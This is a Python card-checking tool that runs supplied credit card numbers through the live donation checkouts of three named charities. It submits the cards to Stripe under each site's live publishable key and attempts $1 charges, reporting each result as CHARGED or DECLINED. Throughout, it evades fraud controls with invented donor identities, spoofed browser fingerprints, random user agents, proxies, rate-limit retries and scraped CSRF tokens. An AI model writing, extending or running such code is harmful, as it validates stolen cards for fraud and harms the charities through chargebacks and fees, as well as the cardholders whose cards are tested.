import asyncio
import itertools
import random
import re
import string
import time
import uuid

import requests as py_requests
from bs4 import BeautifulSoup
from curl_cffi.requests import Session as CffiSession
from fake_useragent import UserAgent
from urllib.parse import quote, quote_plus

_ua = UserAgent()
_gate_index = itertools.count()

_IMPERSONATE_POOL = ["chrome120", "chrome124", "chrome131", "chrome133a", "chrome136"]

FIRST_NAMES = [
    'James', 'John', 'Robert', 'Michael', 'William', 'David', 'Richard',
    'Joseph', 'Thomas', 'Charles', 'Emily', 'Emma', 'Olivia', 'Ava',
    'Isabella', 'Sophia', 'Mia', 'Charlotte', 'Amelia', 'Harper',
]
LAST_NAMES = [
    'Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller',
    'Davis', 'Wilson', 'Taylor', 'Anderson', 'Thomas', 'Jackson', 'White',
    'Harris', 'Martin', 'Thompson', 'Moore', 'Young', 'Allen',
]
STREETS = [
    'Main St', 'Oak Ave', 'Maple Dr', 'Cedar Ln', 'Pine Rd', 'Elm St',
    'Washington Blvd', 'Park Ave', 'Lake Dr', 'Hill Rd',
]
CITIES_STATES_ZIPS = [
    ('Phoenix', 'AZ', '85001'),
    ('Los Angeles', 'CA', '90001'),
    ('Houston', 'TX', '77001'),
    ('Chicago', 'IL', '60601'),
    ('Dallas', 'TX', '75201'),
    ('San Antonio', 'TX', '78201'),
    ('San Diego', 'CA', '92101'),
    ('Jacksonville', 'FL', '32201'),
    ('Austin', 'TX', '78701'),
    ('Columbus', 'OH', '43201'),
]


def _fake_identity():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    email_user = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    city, state, zipcode = random.choice(CITIES_STATES_ZIPS)
    return {
        'first': first, 'last': last, 'full': f"{first} {last}",
        'email': f"{email_user}@gmail.com",
        'address': f"{random.randint(100, 9999)} {random.choice(STREETS)}",
        'city': city, 'state': state, 'zip': zipcode,
    }


# ═══════════════════════════════════════════════════════════════════════════════
# Gate 1: Cambodia (cambodianchildrensfund.org) — from stripe.py
# ═══════════════════════════════════════════════════════════════════════════════

_CCF_DONATE = 'https://www.cambodianchildrensfund.org/donate'
_CCF_PROCESS = 'https://www.cambodianchildrensfund.org/actions/ccf-utilities-module/donation/process-donation'
_CCF_STATUS = 'https://www.cambodianchildrensfund.org/actions/ccf-utilities-module/donation/check-payment-intent-status'
_CCF_PK = 'pk_live_DGW85ChDUW5UGKXzLtL9FJjl00jk99bv7l'

_CCF_PRIVACY = (
    'We%20will%20never%20sell%20your%20data%20and%20we%20work%20hard%20to%20keep'
    '%20your%20details%20secure.%20You%20can%20change%20your%20mind%20anytime%20by'
    '%20emailing%20%3Ca%20target%3D%22_blank%22%20href%3D%22mailto%3Ainfo%40'
    'cambodianchildrensfund.org%22%3Einfo%40cambodianchildrensfund.org%3C%2Fa%3E.'
    '%20For%20further%20details%20on%20how%20your%20data%20is%20used%20and%20stored'
    '%2C%20refer%20to%20our%20Privacy%20Policy.'
)
_CCF_SWITCHED = (
    'tfa_3498%2Ctfa_3317%2Ctfa_3379%2Ctfa_3369%2Ctfa_2851%2Ctfa_2854%2Ctfa_2847'
    '%2Ctfa_3404%2Ctfa_2824%2Ctfa_3327%2Ctfa_2833%2Ctfa_3440'
)


def _gate_cambodia(cc, mm, yy, cvc, proxy_url):
    started = time.perf_counter()
    session = None
    try:
        imp = random.choice(_IMPERSONATE_POOL)
        session = CffiSession(impersonate=imp, proxy=proxy_url, verify=False)
        user_agent = _ua.random
        ident = _fake_identity()

        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4()).replace('-', '')
        sid = str(uuid.uuid4()).replace('-', '')
        csid = str(uuid.uuid4())

        # CSRF + form fields
        resp = None
        for _att in range(4):
            resp = session.get(_CCF_DONATE, headers={'User-Agent': user_agent}, timeout=20)
            if resp.status_code in (403, 429):
                time.sleep(2 + _att * 2)
                continue
            break
        if resp.status_code != 200:
            return {"status": "ERROR", "response": f"CCF HTTP {resp.status_code}", "time": f"{time.perf_counter()-started:.2f}s"}

        page = resp.text
        cm = re.search(r'csrfTokenValue["\']?\s*:\s*["\']([^"\']+)', page)
        if not cm:
            cm = re.search(r'name=["\']CRAFT_CSRF_TOKEN["\'] value=["\']([^"\']+)', page)
        if not cm:
            return {"status": "ERROR", "response": "No CSRF", "time": f"{time.perf_counter()-started:.2f}s"}
        csrf = cm.group(1)

        dcm = re.search(r'tfa_dbControl["\s]*(?:value=)?["\']([^"\']+)', page)
        db_ctrl = dcm.group(1) if dcm else 'da0053756c35be8b8915e24e40681596'
        dfm = re.search(r'tfa_dbFormId["\s]*(?:value=)?["\']([^"\']+)', page)
        db_fid = dfm.group(1) if dfm else '4842588'
        dcnm = re.search(r'tfa_dbCounters["\s]*(?:value=)?["\']([^"\']+)', page)
        db_cnt = dcnm.group(1) if dcnm else '555-ec7920b9523225714387c19c4679172a'

        st_time = int(time.time())

        # Stripe PM
        resp = session.post('https://api.stripe.com/v1/payment_methods', headers={
            'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
            'user-agent': user_agent,
        }, data=(
            f'type=card&billing_details[name]={quote(ident["full"])}'
            f'&billing_details[email]={quote(ident["email"])}'
            f'&billing_details[address][postal_code]={ident["zip"]}'
            f'&card[number]={cc}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}'
            f'&guid={guid}&muid={muid}&sid={sid}'
            f'&payment_user_agent=stripe.js%2Fd91f4a8494%3B+stripe-js-v3%2Fd91f4a8494%3B+card-element'
            f'&referrer=https%3A%2F%2Fwww.cambodianchildrensfund.org'
            f'&time_on_page={random.randint(60000,180000)}'
            f'&client_attribution_metadata[client_session_id]={csid}'
            f'&client_attribution_metadata[merchant_integration_source]=elements'
            f'&client_attribution_metadata[merchant_integration_subtype]=card-element'
            f'&client_attribution_metadata[merchant_integration_version]=2017'
            f'&client_attribution_metadata[wallet_config_id]=df550d7c-427f-49ea-b5a1-e005ae11c874'
            f'&key={_CCF_PK}'
        ), timeout=20)

        try:
            pj = resp.json()
        except Exception:
            return {"status": "ERROR", "response": f"Stripe HTTP {resp.status_code}", "time": f"{time.perf_counter()-started:.2f}s"}
        if 'error' in pj:
            msg = pj['error'].get('message') or pj['error'].get('code') or 'Card error'
            return {"status": "DECLINED", "response": msg, "time": f"{time.perf_counter()-started:.2f}s"}
        pm_id = pj.get('id')
        if not pm_id:
            return {"status": "ERROR", "response": "No PM ID", "time": f"{time.perf_counter()-started:.2f}s"}

        # Donation
        site_h = {
            'accept': '*/*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.cambodianchildrensfund.org', 'referer': _CCF_DONATE,
            'user-agent': user_agent, 'x-requested-with': 'XMLHttpRequest',
        }
        fd = (
            f'tfa_3008=tfa_3009&tfa_3007=false&tfa_3015={quote("United States")}'
            f'&tfa_2811=tfa_2819&tfa_2820=1&tfa_2832=&tfa_2825=tfa_2826&tfa_3346=&tfa_3347=1'
            f'&tfa_2229={quote(ident["full"])}&tfa_2958=&tfa_2960=&tfa_3508=&tfa_3380=&tfa_3506=&tfa_2964='
            f'&tfa_2236={quote(ident["first"])}&tfa_3006={quote(ident["last"])}'
            f'&tfa_2235={quote(ident["email"])}&tfa_2240={quote(ident["address"])}'
            f'&tfa_2242={quote(ident["city"].upper())}&tfa_2956={quote(ident["state"])}'
            f'&tfa_2554={ident["zip"]}&tfa_2861={quote("United States")}'
            f'&tfa_2557=&tfa_2558=&tfa_3470=once'
            f'&tfa_2979=&tfa_2981=&tfa_2983=&tfa_2985=&tfa_2987=&tfa_2989=&tfa_2991='
            f'&tfa_2993={_CCF_PRIVACY}&tfa_2995=&tfa_2997=&tfa_2999=&tfa_3001=&tfa_3003='
            f'&tfa_dbCounters={db_cnt}&tfa_dbFormId={db_fid}&tfa_dbResponseId='
            f'&tfa_dbControl={db_ctrl}&tfa_dbWorkflowSessionUuid=&tfa_dbTimeStarted={st_time}'
            f'&tfa_dbVersionId=5&tfa_switchedoff={_CCF_SWITCHED}'
        )
        resp = session.post(_CCF_PROCESS, headers=site_h, data={
            'isRecurring': 'false', 'paymentMethodId': pm_id, 'chargeAmt': '1',
            'country': 'United States', 'CRAFT_CSRF_TOKEN': csrf,
            'formData': fd, 'commsOptIn': 'false',
        }, timeout=30)
        elapsed = f"{time.perf_counter()-started:.2f}s"

        if resp.status_code != 200:
            return {"status": "ERROR", "response": f"Donate HTTP {resp.status_code}", "time": elapsed}
        try:
            dj = resp.json()
        except Exception:
            t = (resp.text or "").strip()
            if t and 'error' not in t.lower():
                return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}
            return {"status": "ERROR", "response": t[:80] or "Bad response", "time": elapsed}

        if dj.get('status') == 'error' or 'error' in dj:
            msg = dj.get('message')
            if not msg:
                raw = dj.get('error', '')
                msg = raw.get('message') or raw.get('decline_code') if isinstance(raw, dict) else re.sub(r'<[^>]+>', '', raw).strip() if isinstance(raw, str) else str(raw)
            return {"status": "DECLINED", "response": msg or "Declined", "time": elapsed}

        sr = dj.get('stripeResponse', {})
        intent = sr.get('intent', {}) if isinstance(sr, dict) else {}
        pi_id = intent.get('id') if isinstance(intent, dict) else None
        if not pi_id:
            return {"status": "ERROR", "response": "No PI", "time": elapsed}
        if intent.get('status') == 'succeeded':
            return {"status": "CHARGED", "response": "Charged $1", "time": f"{time.perf_counter()-started:.2f}s"}

        # Check status
        resp = session.post(_CCF_STATUS, headers=site_h, data={
            'isRecurring': 'false', 'paymentMethodId': pm_id, 'chargeAmt': '1',
            'country': 'United States', 'CRAFT_CSRF_TOKEN': csrf,
            'formData': fd, 'commsOptIn': 'false', 'paymentIntentId': pi_id,
        }, timeout=20)
        elapsed = f"{time.perf_counter()-started:.2f}s"
        if resp.status_code == 200:
            try:
                sj = resp.json()
                if sj.get('status') == 'error' or 'error' in sj:
                    msg = sj.get('message')
                    if not msg:
                        raw = sj.get('error', '')
                        msg = raw.get('message') if isinstance(raw, dict) else str(raw)
                    return {"status": "DECLINED", "response": msg or "Declined", "time": elapsed}
                si = sj.get('stripeResponse', {})
                si = si.get('intent', {}) if isinstance(si, dict) else {}
                if isinstance(si, dict) and si.get('status') == 'succeeded':
                    return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}
            except Exception:
                pass
        return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}

    except Exception as e:
        elapsed = f"{time.perf_counter()-started:.2f}s"
        msg = str(e)
        if "timeout" in msg.lower():
            return {"status": "ERROR", "response": "Timed out", "time": elapsed}
        if "proxy" in msg.lower():
            return {"status": "ERROR", "response": "Proxy error", "time": elapsed}
        return {"status": "ERROR", "response": msg[:80], "time": elapsed}
    finally:
        if session:
            try:
                session.close()
            except Exception:
                pass


# ═══════════════════════════════════════════════════════════════════════════════
# Gate 2: ActionNetwork (makethempay.org.uk) — from kamal.py
# ═══════════════════════════════════════════════════════════════════════════════

_AN_WIDGET = (
    'https://actionnetwork.org/widgets/v5/fundraising/support-us-with-a-donation'
    '?can_widget_id_toframe=&csp_origin=https%3A%2F%2Fwww.makethempay.org.uk'
    '&css=&source=widget&email_referrer=undefined&mobile_message_referrer=undefined'
    '&amount=undefined&oneclick=undefined&recurring=undefined&period=undefined'
    '&kiosk=undefined&style=&redirect_url=https%3A%2F%2Fwww.makethempay.org.uk%2Fdonate%2F'
    '&test_mode=&action_test=&subscription_group=&subscription_user='
    '&subscription_referrer=&mobile_subscription_group=&mobile_subscription_user='
    '&mobile_subscription_referrer='
)
_AN_DONATE = 'https://actionnetwork.org/fundraising/support-us-with-a-donation/donations'
_AN_PK = 'pk_live_ttbprC7gv1ollbkoXB36Q0r6'


def _gate_actionnetwork(cc, mm, yy, cvc, proxy_url):
    started = time.perf_counter()
    session = None
    try:
        imp = random.choice(_IMPERSONATE_POOL)
        session = CffiSession(impersonate=imp, proxy=proxy_url, verify=False)
        user_agent = _ua.random
        ident = _fake_identity()

        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4())
        sid = str(uuid.uuid4())

        # CSRF
        resp = None
        for _att in range(4):
            resp = session.get(_AN_WIDGET, headers={
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5', 'User-Agent': user_agent,
            }, timeout=20)
            if resp.status_code in (403, 429):
                time.sleep(2 + _att * 2)
                continue
            break
        if resp.status_code != 200:
            return {"status": "ERROR", "response": f"AN HTTP {resp.status_code}", "time": f"{time.perf_counter()-started:.2f}s"}

        soup = BeautifulSoup(resp.text, 'html.parser')
        tok_input = soup.find('input', {'name': 'authenticity_token'})
        csrf = tok_input['value'] if tok_input and tok_input.get('value') else ''
        if not csrf:
            return {"status": "ERROR", "response": "No CSRF", "time": f"{time.perf_counter()-started:.2f}s"}

        # Stripe token
        resp = session.post('https://api.stripe.com/v1/tokens', headers={
            'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
            'user-agent': user_agent,
        }, data=(
            f'time_on_page={random.randint(30000,120000)}'
            f'&guid={guid}&muid={muid}&sid={sid}'
            f'&key={_AN_PK}'
            f'&payment_user_agent=stripe.js%2F78ef418'
            f'&card[number]={cc}&card[cvc]={cvc}'
            f'&card[exp_month]={mm}&card[exp_year]={yy}'
            f'&card[address_zip]={ident["zip"]}'
            f'&card[name]={quote_plus(ident["full"])}'
            f'&card[address_line1]={quote_plus(ident["address"])}'
            f'&card[address_city]={quote_plus(ident["city"])}'
            f'&card[address_country]=US&card[address_state]={ident["state"]}'
        ), timeout=20)

        sj = resp.json()
        elapsed = f"{time.perf_counter()-started:.2f}s"
        if 'error' in sj:
            msg = sj['error'].get('message') or sj['error'].get('code') or 'Card error'
            return {"status": "DECLINED", "response": msg, "time": elapsed}
        tok = sj.get('id', '')
        if not tok.startswith('tok_'):
            return {"status": "ERROR", "response": "Tokenization failed", "time": elapsed}

        # Donation
        resp = session.post(_AN_DONATE, headers={
            'accept': 'text/html, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://actionnetwork.org', 'referer': _AN_WIDGET,
            'user-agent': user_agent,
        }, data={
            'utf8': '✓', 'authenticity_token': csrf, 'version': 'v5',
            'currency': 'gbp', 'redirect': '',
            'donation[amount]': 'other', 'donation[custom_amount]': '1',
            'donation[recurring_period]': 'recurring_monthly',
            'Group_228592': 'donate_split1',
            'donation[first_name]': ident['first'], 'donation[last_name]': ident['last'],
            'donation[email]': ident['email'], 'donation[address]': ident['address'],
            'donation[city]': ident['city'], 'donation[state]': ident['state'],
            'donation[country]': 'US', 'donation[zip_code]': ident['zip'],
            'new_credit_card': 'true', 'donation[tip_amount]': '0',
            'donation[total_amount]': '1', 'source': 'widget',
            'subscription[sub_group_id]': '335473',
            'subscription[http_referer]': 'www.makethempay.org.uk',
            'subscription[source]': 'widget', 'subscription[action_test]': '',
            'donation[tag_list]': '',
            'credit_card_last_digits': cc[-4:],
            'stripe_credit_card_token': tok, 'format': 'js',
        }, timeout=25)

        elapsed = f"{time.perf_counter()-started:.2f}s"
        text = (resp.text or "").strip()

        if text.startswith('<!DOCTYPE') or text.startswith('<html'):
            return {"status": "ERROR", "response": "Site blocked", "time": elapsed}
        try:
            rj = resp.json()
        except Exception:
            if resp.status_code == 200 and text and 'error' not in text.lower():
                return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}
            return {"status": "ERROR", "response": text[:80] or "Empty", "time": elapsed}

        if 'error' in rj:
            raw = rj['error']
            clean = re.sub(r'<[^>]+>', '', raw).strip() if isinstance(raw, str) else str(raw)
            seen = set()
            parts = [s.strip() for s in re.split(r'[\n.]+', clean) if s.strip() and s.strip() not in seen and not seen.add(s.strip())]
            msg = '. '.join(parts) if parts else "Declined"
            return {"status": "DECLINED", "response": msg, "time": elapsed}

        if resp.status_code == 200:
            return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}
        return {"status": "DECLINED", "response": text[:80] or "Declined", "time": elapsed}

    except Exception as e:
        elapsed = f"{time.perf_counter()-started:.2f}s"
        msg = str(e)
        if "timeout" in msg.lower():
            return {"status": "ERROR", "response": "Timed out", "time": elapsed}
        if "proxy" in msg.lower():
            return {"status": "ERROR", "response": "Proxy error", "time": elapsed}
        return {"status": "ERROR", "response": msg[:80], "time": elapsed}
    finally:
        if session:
            try:
                session.close()
            except Exception:
                pass


# ═══════════════════════════════════════════════════════════════════════════════
# Gate 3: WooCommerce (forcesforchange.org) — from gate.py
# ═══════════════════════════════════════════════════════════════════════════════

_WC_SITE = 'https://forcesforchange.org'
_WC_PK = (
    'pk_live_51RJd5fGlfOdBh4Nl2YUzFnY6zYb5IEAkHYSatP353K0wRioIydSEkrK'
    'fWMrApQmyNrPafBOqLy4KQ4a5O3aVODi500IGgjyNG6'
)


def _gate_woocommerce(cc, mm, yy, cvc, proxy_url):
    started = time.perf_counter()
    try:
        user_agent = _ua.random
        ident = _fake_identity()

        session = py_requests.Session()
        if proxy_url:
            session.proxies = {"http": proxy_url, "https": proxy_url}

        init_h = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9', 'user-agent': user_agent,
        }

        # Donate page
        init_resp = session.get(f'{_WC_SITE}/donate/', headers=init_h, timeout=30)

        # Add to cart
        pid_m = (
            re.search(r'["\']add-to-cart["\']\s*value=["\'](\d+)["\']', init_resp.text)
            or re.search(r'\?add-to-cart=(\d+)', init_resp.text)
            or re.search(r'"product_id"\s*:\s*(\d+)', init_resp.text)
        )
        if pid_m:
            session.post(f'{_WC_SITE}/', params={'wc-ajax': 'add_to_cart'}, headers={
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': _WC_SITE, 'referer': f'{_WC_SITE}/donate/',
                'user-agent': user_agent, 'x-requested-with': 'XMLHttpRequest',
            }, data={'product_id': pid_m.group(1), 'quantity': '1'}, timeout=30)

        # Checkout nonce
        checkout_page = session.get(f'{_WC_SITE}/checkout/', headers=init_h, timeout=30)
        nm = (
            re.search(r'"woocommerce-process-checkout-nonce"\s*value="([^"]+)"', checkout_page.text)
            or re.search(r'"checkout_nonce"\s*:\s*"([^"]+)"', checkout_page.text)
        )
        nonce = nm.group(1) if nm else ''
        if not nonce:
            return {"status": "ERROR", "response": "No nonce", "time": f"{time.perf_counter()-started:.2f}s"}

        stripe_mid = session.cookies.get('__stripe_mid', str(uuid.uuid4()))
        stripe_sid = session.cookies.get('__stripe_sid', str(uuid.uuid4()))

        # Stripe PM
        stripe_resp = py_requests.post('https://api.stripe.com/v1/payment_methods', headers={
            'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
            'user-agent': user_agent,
        }, data=(
            f'billing_details[name]={quote_plus(ident["full"])}'
            f'&billing_details[email]={quote_plus(ident["email"])}'
            f'&billing_details[address][city]={quote_plus(ident["city"])}'
            f'&billing_details[address][country]=US'
            f'&billing_details[address][line1]={quote_plus(ident["address"])}'
            f'&billing_details[address][line2]='
            f'&billing_details[address][postal_code]={ident["zip"]}'
            f'&billing_details[address][state]={ident["state"]}'
            f'&type=card&card[number]={cc}&card[cvc]={cvc}'
            f'&card[exp_year]={yy}&card[exp_month]={mm}'
            f'&allow_redisplay=unspecified&pasted_fields=number'
            f'&payment_user_agent=stripe.js%2Fc891fde8fc%3B+stripe-js-v3%2Fc891fde8fc'
            f'%3B+payment-element%3B+deferred-intent'
            f'&referrer=https%3A%2F%2Fforcesforchange.org'
            f'&time_on_page={random.randint(30000,120000)}'
            f'&guid={stripe_mid}&muid={stripe_mid}&sid={stripe_sid}'
            f'&key={_WC_PK}&_stripe_version=2024-06-20'
        ), timeout=30, proxies={"http": proxy_url, "https": proxy_url} if proxy_url else None)

        sj = stripe_resp.json()
        elapsed = f"{time.perf_counter()-started:.2f}s"
        pm_id = sj.get('id', '')
        if not pm_id.startswith('pm_'):
            msg = sj.get('error', {}).get('message') or sj.get('error', {}).get('code') or 'PM failed'
            return {"status": "DECLINED", "response": msg, "time": elapsed}

        # WooCommerce checkout
        resp = session.post(f'{_WC_SITE}/', params={'wc-ajax': 'checkout'}, headers={
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': _WC_SITE, 'referer': f'{_WC_SITE}/donate/',
            'user-agent': user_agent, 'x-requested-with': 'XMLHttpRequest',
        }, data=(
            f'wc_order_attribution_source_type=typein'
            f'&wc_order_attribution_referrer=(none)'
            f'&wc_order_attribution_utm_campaign=(none)'
            f'&wc_order_attribution_utm_source=(direct)'
            f'&wc_order_attribution_utm_medium=(none)'
            f'&wc_order_attribution_utm_content=(none)'
            f'&wc_order_attribution_utm_id=(none)'
            f'&wc_order_attribution_utm_term=(none)'
            f'&wc_order_attribution_utm_source_platform=(none)'
            f'&wc_order_attribution_utm_creative_format=(none)'
            f'&wc_order_attribution_utm_marketing_tactic=(none)'
            f'&wc_order_attribution_session_entry=https%3A%2F%2Fforcesforchange.org%2Fdonate%2F'
            f'&wc_order_attribution_session_pages=1'
            f'&wc_order_attribution_session_count=1'
            f'&billing_email={quote_plus(ident["email"])}'
            f'&billing_first_name={quote_plus(ident["first"])}'
            f'&billing_last_name={quote_plus(ident["last"])}'
            f'&billing_country=US'
            f'&billing_address_1={quote_plus(ident["address"])}'
            f'&billing_address_2='
            f'&billing_city={quote_plus(ident["city"])}'
            f'&billing_state={ident["state"]}'
            f'&billing_postcode={ident["zip"]}'
            f'&billing_phone='
            f'&lang=en'
            f'&payment_method=stripe'
            f'&wc-stripe-payment-method-upe='
            f'&wc_stripe_selected_upe_payment_type='
            f'&wc-stripe-is-deferred-intent=1'
            f'&woocommerce-process-checkout-nonce={nonce}'
            f'&_wp_http_referer=%2F%3Fwc-ajax%3Dupdate_order_review'
            f'&wc-stripe-payment-method={pm_id}'
        ), timeout=30)

        elapsed = f"{time.perf_counter()-started:.2f}s"
        try:
            cj = resp.json()
        except Exception:
            return {"status": "ERROR", "response": resp.text[:200], "time": elapsed}

        if cj.get("result") == "success":
            return {"status": "CHARGED", "response": "Charged $1", "time": elapsed}

        msg = ""
        if isinstance(cj.get("messages"), str):
            msg = re.sub(r'<[^>]+>', '', cj["messages"]).strip()
        if not msg:
            msg = cj.get("message") or cj.get("code") or "Declined"
        return {"status": "DECLINED", "response": msg, "time": elapsed}

    except Exception as e:
        elapsed = f"{time.perf_counter()-started:.2f}s"
        return {"status": "ERROR", "response": str(e)[:200], "time": elapsed}


# ═══════════════════════════════════════════════════════════════════════════════
# Round-robin rotation
# ═══════════════════════════════════════════════════════════════════════════════

_GATES = [_gate_cambodia]


def _process_card_sync(cc, mm, yy, cvc, proxy_url=None):
    idx = next(_gate_index) % len(_GATES)
    return _GATES[idx](cc, mm, yy, cvc, proxy_url)


def warm_csrf_pool(proxy_url=None, count=0):
    pass


async def process_card(cc, mm, yy, cvc, proxy_url=None):
    return await asyncio.to_thread(_process_card_sync, cc, mm, yy, cvc, proxy_url)
